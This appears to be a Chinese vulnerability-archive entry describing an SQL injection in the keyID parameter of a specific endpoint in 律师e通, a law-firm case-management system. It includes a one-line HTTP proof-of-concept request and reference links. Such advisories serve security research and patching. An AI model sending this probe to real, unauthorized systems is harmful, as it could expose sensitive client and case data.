---
title: 律师e通 /caseprocess/jsonData/interfaceData.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 律师e通
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/tm_lksDZcofNKGPg_pH0Mf8N3gKOhXib_PqVZO_O2w6EGpPbt1AfrwVNyTREmKzet2Y54CTEfLjf9Ba80fQp8Gmc226q6U9hWiPKSyhw3YUphDqYGDOdECpatA
references:
- https://cn.t00ls.com/articles-59617.html
- https://www.ddpoc.com/DVB-2026-11058.html
- https://www.ddpoc.com/DVB-2026-11081.html
- https://www.ddpoc.com/DVB-2026-11118.html
- https://zone.ci/aliyun/ali_nonvd/262643.html
---

# 律师e通 /caseprocess/jsonData/interfaceData.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tm_lksDZcofNKGPg_pH0Mf8N3gKOhXib_PqVZO_O2w6EGpPbt1AfrwVNyTREmKzet2Y54CTEfLjf9Ba80fQp8Gmc226q6U9hWiPKSyhw3YUphDqYGDOdECpatA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：律师e通
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

律师e通是一款面向律师行业的案件管理系统，提供案件管理、客户管理、日程管理等核心功能。其 /caseprocess/jsonData/interfaceData.ashx 接口存在SQL注入漏洞，攻击者可通过 keyID 参数构造恶意SQL语句，获取数据库敏感信息。

## PoC

```http
GET /caseprocess/jsonData/interfaceData.ashx?param=loadCaseInfo&keyID=1'
```

独立文件：[`pocs/2026/2026_律师e通-caseprocess-jsondata-interfacedata-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_律师e通-caseprocess-jsondata-interfacedata-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn.t00ls.com/articles-59617.html
- https://www.ddpoc.com/DVB-2026-11058.html
- https://www.ddpoc.com/DVB-2026-11081.html
- https://www.ddpoc.com/DVB-2026-11118.html
- https://zone.ci/aliyun/ali_nonvd/262643.html
